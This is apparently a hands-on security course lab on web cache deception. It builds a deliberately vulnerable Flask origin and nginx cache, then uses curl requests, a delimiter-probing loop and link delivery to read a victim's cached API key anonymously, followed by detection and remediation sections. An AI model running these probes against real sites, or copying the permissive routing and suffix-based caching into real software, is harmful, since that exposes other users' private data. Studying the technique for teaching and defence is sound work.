# Lab: Cache Deception

Put a real nginx reverse proxy in front of a private account page, trick the victim's browser into requesting that page under a URL the cache believes is a stylesheet, and then read the victim's API key out of the cache from an unauthenticated session.

> [!warning] Authorized use only
> Run this only against the disposable target described below, on an isolated host. Bind every
> listener to `127.0.0.1`. Cache deception on a live site poisons a shared cache for *other real
> users*, and reading the result is unauthorised access to their data — this is only ever lawful
> against infrastructure you own or are contracted in writing to test.

**Module:** HTTP Desync and Caching · **Target:** self-built Flask origin + `nginx:alpine` reverse proxy (both written below) · **Difficulty:** Advanced · **Time:** ~60 min · **OWASP:** A05:2021

---

## Objective

Prove a complete web cache deception chain and be able to name each of the three independent conditions it requires. By the end you will have:

1. Stood up a cache/origin pair whose caching rule is decided by **URL suffix** rather than by the origin's own `Cache-Control`.
2. Confirmed that the origin's router accepts an arbitrary trailing path segment on `/account`.
3. Captured a **victim's** private response into the shared cache by requesting `/account/style.css` with the victim's cookie.
4. Retrieved that exact response **with no cookie at all**, and shown `X-Cache-Status: HIT` proving it came from the cache and not the origin.
5. Measured which path-confusion delimiters work against this stack and which do not, as a table of captured results.
6. Re-run the same attack against a hardened configuration and shown the leak disappear.

The chain is worth building yourself because the interesting part is not the payload — it is that no single component is misconfigured in a way its own maintainer would recognise. The origin is happy, the cache is happy, and the data leaks anyway.

## Prerequisites

Knowledge:

- The difference between a *cache key* and a *cache rule*, and why `Vary` exists. Read [[Web-Cache-Deception]] first — this lab is its hands-on companion.
- How a reverse proxy decides whether a response is cacheable. [[Web-Cache-Poisoning]] covers the sibling attack that abuses the same key/rule gap in the opposite direction.
- Comfort reading a raw HTTP response including its headers.

Tooling:

- Docker, for the `nginx:alpine` cache. Verified here on the image tagged `nginx:alpine`, which reported **nginx/1.31.4** in its `Server` header — check your own pull, the tag moves.
- `python3` with Flask for the origin. Verified on **Python 3.13.14 / Flask 3.1.3**.
- `curl`. Nothing else.

> [!note] No Burp Suite required
> Burp Suite is **not installed on the authoring host**. Its Repeater is the usual comfortable way
> to iterate delimiters, and the documented workflow is in
> [PortSwigger's own documentation](https://portswigger.net/burp/documentation) — but every step
> below is a `curl` invocation, because what matters is the exact bytes of the request line, and
> `curl` shows you those.

## Environment Setup

### 1. Check both ports are free

```bash
ss -ltn | grep -E ':(5007|8088)\b' || echo 'both free'
```

### 2. Write the origin application

```bash
mkdir -p ~/labs/cache-deception && cd ~/labs/cache-deception
```

Save as `backend.py`:

```python
#!/usr/bin/env python3
"""Origin application behind a caching reverse proxy.
Two flaws: the account page carries no Cache-Control, and the router accepts
any trailing path segment on /account."""
from flask import Flask, request, make_response

app = Flask(__name__)
SESSIONS = {"sess-carlos-9f83": "carlos", "sess-wiener-1a2b": "wiener"}
DATA = {
    "carlos": {"email": "carlos@example.net", "apikey": "sk-live-carlos-4417"},
    "wiener": {"email": "wiener@example.net", "apikey": "sk-live-wiener-9911"},
}

@app.get("/login")
def login():
    who = request.args.get("as", "carlos")
    sid = [k for k, v in SESSIONS.items() if v == who][0]
    r = make_response("logged in as %s\n" % who)
    r.set_cookie("session", sid)
    return r

@app.get("/account")
@app.get("/account/<path:trailing>")          # <-- permissive routing
def account(trailing=None):
    user = SESSIONS.get(request.cookies.get("session", ""))
    if not user:
        return make_response("please log in\n", 401)
    d = DATA[user]
    body = ("ACCOUNT PAGE\nuser: %s\nemail: %s\napi key: %s\n"
            "(requested path: %s)\n" % (user, d["email"], d["apikey"], request.path))
    r = make_response(body)
    r.headers["Content-Type"] = "text/plain; charset=utf-8"
    return r                                   # <-- no Cache-Control at all

@app.get("/static/app.css")
def css():
    r = make_response("body{font-family:sans-serif}\n")
    r.headers["Content-Type"] = "text/css"
    r.headers["Cache-Control"] = "public, max-age=600"
    return r

if __name__ == "__main__":
    app.run(host="127.0.0.1", port=5007, threaded=True)
```

### 3. Write the cache configuration

Save as `nginx.conf`. Read the `location ~*` block carefully — it is the whole bug, and it is a pattern you will find in production:

```nginx
events {}
http {
    proxy_cache_path /tmp/nginxcache levels=1:2 keys_zone=STATIC:10m max_size=64m;
    server {
        listen 127.0.0.1:8088;

        # The misconfiguration: "if it ends in a static extension, it is static".
        location ~* \.(css|js|png|jpg|ico|svg|woff2)$ {
            proxy_pass         http://127.0.0.1:5007;
            proxy_cache        STATIC;
            proxy_cache_key    "$scheme$request_method$host$request_uri";   # cookies not in the key
            proxy_cache_valid  200 5m;
            proxy_ignore_headers Cache-Control Set-Cookie Expires;
            add_header X-Cache-Status $upstream_cache_status always;
        }

        location / {
            proxy_pass http://127.0.0.1:5007;
            proxy_set_header Cookie $http_cookie;
            add_header X-Cache-Status "BYPASS" always;
        }
    }
}
```

Three decisions in that block combine into the vulnerability, and each was made for a defensible reason:

| Directive | Why somebody wrote it | What it costs |
| --- | --- | --- |
| `location ~* \.(css\|js\|png…)$` | "Static assets should be cached, and static assets have extensions." | The *rule* now depends on a suffix the attacker controls, not on what the origin says. |
| `proxy_cache_key "…$request_uri"` | Standard key; short and fast. | The `Cookie` header is absent from the key, so every user shares one entry. |
| `proxy_ignore_headers Cache-Control Set-Cookie` | "Our CMS emits `no-cache` on assets by mistake; force them cached." | The origin's only chance to say *do not cache this* is thrown away. |

### 4. Start both, then verify

```bash
python3 backend.py &
docker run -d --name cachelab --network host \
  -v "$PWD/nginx.conf:/etc/nginx/nginx.conf:ro" nginx:alpine
```

```bash
curl -s -i http://127.0.0.1:8088/static/app.css | head -3
```

```text
HTTP/1.1 200 OK
Server: nginx/1.31.4
Date: Thu, 20 Aug 2026 15:36:12 GMT
```

```bash
curl -s -i http://127.0.0.1:8088/account | head -1
```

```text
HTTP/1.1 401 UNAUTHORIZED
```

Unauthenticated access to `/account` is refused. That is the baseline the attack has to beat.

---

## Walkthrough

### Step 1 — Establish that the origin routes trailing junk to the same handler

This is the precondition most people skip, and it is the one that decides whether the target is exploitable at all. Ask the origin directly, in the victim's session:

```http
GET /account/style.css HTTP/1.1
Host: 127.0.0.1:8088
Cookie: session=sess-carlos-9f83
```

```text
ACCOUNT PAGE
user: carlos
email: carlos@example.net
api key: sk-live-carlos-4417
(requested path: /account/style.css)
```

The last line is the tell. The origin served the account page and told you the path it thought it received. A router that returned `404` here would end the attack immediately — which is exactly why the fix in [Remediation](#remediation) starts there.

### Step 2 — Confirm the cache rule fires on that URL

Send the same request through the proxy and read the status header:

```bash
curl -s -D- -o /dev/null --cookie 'session=sess-carlos-9f83' \
  'http://127.0.0.1:8088/account/style.css' | grep -iE '^(HTTP|X-Cache)'
```

```text
HTTP/1.1 200 OK
X-Cache-Status: MISS
```

`MISS` — not `BYPASS`. The proxy has decided this response is a cacheable static asset and has just written the victim's private page into the shared cache. In this lab you get an explicit `X-Cache-Status` header because the configuration adds one; in the wild you infer the same thing from `Age`, `X-Cache`, `CF-Cache-Status`, `X-Drupal-Cache`, or simply from response time collapsing on the second request.

### Step 3 — Read the victim's data with no session at all

This is the whole attack. A different client, no cookie, same URL:

```http
GET /account/style.css HTTP/1.1
Host: 127.0.0.1:8088
```

```text
HTTP/1.1 200 OK
X-Cache-Status: HIT
```

```text
ACCOUNT PAGE
user: carlos
email: carlos@example.net
api key: sk-live-carlos-4417
(requested path: /account/style.css)
```

`HIT` proves the bytes came from the cache rather than from the origin — the origin was never asked, and would have answered `401` if it had been. An anonymous request just read a named user's live API key.

### Step 4 — Confirm the control case

```bash
curl -s -i 'http://127.0.0.1:8088/account' | sed -n '1p;/X-Cache/p'
```

```text
HTTP/1.1 401 UNAUTHORIZED
X-Cache-Status: BYPASS
```

The unadorned path is not cached and is still protected. Nothing about the application's authentication is broken; the deception is entirely in the URL.

### Step 5 — Map which delimiters this stack accepts

Different cache/origin pairs disagree about where a path ends. The productive technique is to enumerate delimiters and record what each one does at *both* layers. Captured against this stack:

| Probe path | Origin status | Cache status | Anonymous read leaks? |
| --- | --- | --- | --- |
| `/account/style.css` | 200 | HIT | yes |
| `/account%2Fstyle.css` | 200 | HIT | yes |
| `/account;style.css` | 404 | MISS | no |
| `/account%3Fx.css` | 404 | MISS | no |
| `/account%23x.css` | 404 | MISS | no |
| `/account/..%2Fstyle.css` | 200 | HIT | yes |

Two lessons from that table. First, `%2F` worked because nginx forwarded the encoded slash and Werkzeug's `<path:…>` converter accepted it — a different origin framework would decode and re-route, and the result would flip. Second, the semicolon and encoded-`?`/`#` variants failed *here* but are the canonical ones against Java (`;` path parameters) and against caches that truncate at `?` while the origin does not. **Do not carry this table to another target.** Re-run the probe; the answer is a property of the pair, not of the technique.

The generic loop is worth keeping:

```bash
for p in '/account/style.css' '/account%2Fstyle.css' '/account;style.css' \
         '/account%3Fx.css' '/account%23x.css' '/account/..%2Fstyle.css'; do
  printf '%-28s ' "$p"
  cs=$(curl -s -D- -o /dev/null --cookie 'session=sess-carlos-9f83' \
        "http://127.0.0.1:8088$p" | grep -i 'x-cache-status' | tr -d '\r' | cut -d' ' -f2)
  anon=$(curl -s "http://127.0.0.1:8088$p" | head -2 | tr '\n' ' ')
  echo "cache=$cs anon=[$anon]"
done
```

### Step 6 — Understand why three separate conditions are required

Write these down; a report that names only one of them will be closed as "working as designed" by whichever team owns the other two.

1. **The cache decides by URL, not by origin instruction.** Suffix matching, or a rule list keyed on extension.
2. **The origin serves private content at the deceptive URL.** Permissive routing, trailing-slash tolerance, or a catch-all route.
3. **The cache key omits the identity dimension.** No `Cookie` in the key, no `Vary: Cookie` honoured.

Remove any one and the chain breaks. That is also the remediation strategy: fix at least two, because you do not control whether a future CDN change re-introduces the third.

### Step 7 — Deliver it to a victim

For completeness, the delivery step that turns this from a lab into an attack is trivially ordinary: any link the victim's authenticated browser follows will do — an email, a chat message, an `<img src>` on a page they visit. The victim's browser attaches their cookie because it is a same-site top-level GET, the response lands in the shared cache keyed only on the URL, and the attacker polls that URL until it turns into a `HIT`. No script execution, no CSRF token to defeat, no user interaction beyond a click.

---

## Expected Result

> [!success] Proof of exploitation
> A request to `/account/style.css` carrying `Cookie: session=sess-carlos-9f83` returned
> `X-Cache-Status: MISS` and carlos's account page. The **identical URL requested with no cookie**
> then returned `X-Cache-Status: HIT` and the same body — `user: carlos`,
> `api key: sk-live-carlos-4417` — while a request to `/account` with no cookie still returned
> `401 UNAUTHORIZED`. An unauthenticated client read a named user's live API key out of the shared
> cache, and the application's authentication was never bypassed.

## Detection

Cache deception is one of the more detectable web attacks, because the evidence is a *shape* in the access log rather than a payload, and both the cache and the origin see part of it.

| Source | Signal |
| --- | --- |
| Cache/CDN access log | The same URL requested first with a `Cookie` header and then without it, seconds apart, from different client IPs. This pairing is the single strongest indicator. |
| Cache/CDN access log | Cache entries whose key path does not exist in the deployed static asset manifest — `/account/style.css` is not a file anybody shipped. |
| Origin access log | A burst of requests to real application routes carrying implausible static-looking suffixes (`.css`, `.js`, `.woff2`) and returning `200` with `Content-Type: text/plain` or `text/html`. |
| Origin access log | Requests containing `%2F`, `%3F`, `%23`, `;` or `..%2f` inside an application path. |
| Cache metrics | A rise in the number of distinct cache keys under a route prefix that should have a small, fixed asset set. |

Two honest limits. First, the attacker's *read* is a cache `HIT`, so the **origin never sees it** — if you only instrument the application, the exfiltration itself is invisible and you will only ever see the victim's own (entirely legitimate-looking) request. Second, the victim's request is indistinguishable from a mis-typed link unless you correlate it with the later cookie-less request for the same key.

The high-value detection rule, therefore, is a correlation rule at the edge: *alert when a URL is first requested with credentials and subsequently served from cache to a request without credentials.* Everything else is a weaker proxy for it.

A useful proactive check, which you can run as a scheduled job rather than waiting for an alert:

```bash
# Every route the application actually serves, probed with a static suffix.
# Any 200 here is a routing precondition waiting for a cache rule to meet it.
while read -r route; do
  code=$(curl -s -o /dev/null -w '%{http_code}' --cookie "session=$SESSION" \
         "https://target.example$route/probe.css")
  [ "$code" = "200" ] && echo "PERMISSIVE ROUTING: $route"
done < routes.txt
```

## Remediation

Fix at least two of the three conditions. Fixing one is a configuration change that a future CDN migration can silently undo.

**1. Make the origin refuse the deceptive URL.** This is the strongest fix because it does not depend on the cache at all.

```python
@app.get("/account")                       # exact route only; no <path:trailing>
def account():
    ...
```

Any request to `/account/style.css` now returns `404` from the origin, so there is nothing private for the cache to store. Where a framework's router is permissive by default, enforce it in the reverse proxy instead with an exact `location = /account` and a default-deny for unknown paths under application prefixes.

**2. Have the origin label private responses, and make the cache obey.**

```python
    r.headers["Cache-Control"] = "no-store, private"
    r.headers["Vary"] = "Cookie"
```

```nginx
        location ~* \.(css|js|png|jpg|ico|svg|woff2)$ {
            proxy_pass         http://127.0.0.1:5007;
            proxy_cache        STATIC;
            proxy_cache_key    "$scheme$request_method$host$request_uri";
            proxy_cache_valid  200 5m;
            proxy_cache_bypass $http_cookie;     # do not serve from cache for a request with cookies
            proxy_no_cache     $http_cookie;     # do not store a response to a request with cookies
            add_header X-Cache-Status $upstream_cache_status always;
        }
```

Note what changed: `proxy_ignore_headers Cache-Control Set-Cookie Expires` is **gone**. That directive is the reason the origin's instruction was ignored, and removing it is not optional.

Re-run the attack against the hardened pair:

```text
=== fixed: victim ===
HTTP/1.1 200 OK
Cache-Control: no-store, private
Vary: Cookie
X-Cache-Status: BYPASS

=== fixed: attacker ===
HTTP/1.1 401 UNAUTHORIZED
please log in
```

`BYPASS` instead of `MISS` means nothing was written; the attacker's follow-up therefore reaches the origin and is refused.

**3. Serve static assets from a path prefix that the application never routes.** Match `location ^~ /static/` rather than a suffix regex, so the cache rule cannot be reached by decorating an application URL. This is the change that survives a framework upgrade.

Defence in depth, in priority order:

1. Exact routing at the origin — remove the catch-all that makes `/account/anything` valid.
2. Prefix-based cache rules — never suffix-based.
3. `Cache-Control: no-store, private` on every authenticated response, with the cache configured to honour it.
4. Identity in the cache key (or `Vary: Cookie`) wherever a route can serve per-user content at all.
5. Short `proxy_cache_valid` on anything not provably static, so a mistake has a bounded blast radius.

The tempting-but-wrong fix is to add the specific leaking path to a cache deny-list. It closes `/account/style.css` and leaves `/account/style.js`, `/profile/x.png` and every route added next quarter.

## Cleanup

```bash
docker rm -f cachelab
pkill -f 'python3 backend.py'
rm -rf ~/labs/cache-deception
```

The cache lives inside the container at `/tmp/nginxcache`, so removing the container removes the stored victim data. If you ran nginx on the host instead, delete that directory explicitly — a lab that leaves a cached account page on disk is a lab that leaked.

## Troubleshooting

| Symptom | Cause | Fix |
| --- | --- | --- |
| `docker: port is already allocated` or nginx exits immediately | Port 8088 in use, or `--network host` conflicting with an existing listener. | `ss -ltn \| grep 8088`, pick another port and change both `nginx.conf` and the URLs. |
| Every response is `X-Cache-Status: BYPASS` | The request did not match the suffix `location` block. | Check the URL really ends in one of the listed extensions; a trailing `?x=1` after `.css` still matches, a trailing `/` does not. |
| The victim request returns `404` | The origin router rejected the trailing segment. | Confirm both `@app.get("/account")` and `@app.get("/account/<path:trailing>")` are present. |
| Anonymous read returns `401`, not the cached page | The cache entry expired or was never written. | Re-send the victim request, confirm `MISS`, then read within `proxy_cache_valid` (5 minutes here). |
| `X-Cache-Status` header is absent | `add_header` is not applied because another `add_header` exists in an inner block. | nginx `add_header` does not inherit once redefined; declare it in the block that handles the request. |
| nginx cannot reach the backend | `--network host` unavailable (Docker Desktop, macOS, rootless). | Bind the backend to `0.0.0.0`, publish a port, and `proxy_pass` to `host.docker.internal`. |

## References

- PortSwigger Web Security Academy — Web cache deception: <https://portswigger.net/web-security/web-cache-deception>
- OWASP Web Security Testing Guide — Testing for Web Cache Deception (WSTG-ATHZ): <https://owasp.org/www-project-web-security-testing-guide/>
- MDN — `Cache-Control`: <https://developer.mozilla.org/en-US/docs/Web/HTTP/Headers/Cache-Control>
- MDN — `Vary`: <https://developer.mozilla.org/en-US/docs/Web/HTTP/Headers/Vary>
- RFC 9111, HTTP Caching (IETF) — storing responses to authenticated requests, §3.5: <https://www.rfc-editor.org/rfc/rfc9111>
- nginx documentation — `ngx_http_proxy_module` (`proxy_cache_key`, `proxy_no_cache`, `proxy_ignore_headers`): <https://nginx.org/en/docs/http/ngx_http_proxy_module.html>
- CWE-524: Use of Cache Containing Sensitive Information: <https://cwe.mitre.org/data/definitions/524.html>

## Related

- [[Web-Cache-Deception]] — the technique note this lab drills, including the variants against CDN-specific rule engines.
- [[Web-Cache-Poisoning]] — the mirror attack: same key/rule gap, but the attacker writes the entry instead of reading it.
- [[Web-Cache-Poisoning-via-Ambiguous-Requests]] — how parser disagreement between cache and origin creates the same class of gap.
- [[Cache-Control-for-Sensitive-Responses]] — the header discipline that removes condition two on every authenticated route at once.
- [[Lab-Request-Smuggling-Detection]] — the other lab in this course where cache and origin disagree about where a request ends.
- [[Request-Tunnelling]] — a further way front-end and back-end views of a request diverge.
- [[HTTP-Desync-and-Caching/Readme|HTTP Desync and Caching]] — the module hub for this whole family.
- [[Protocol-Level-Assessment]] — the capstone that tests a full cache/proxy chain rather than one route.
- [[Practical-Labs/Lab-Template|Lab Template]] — the shared structure every lab in this folder follows.
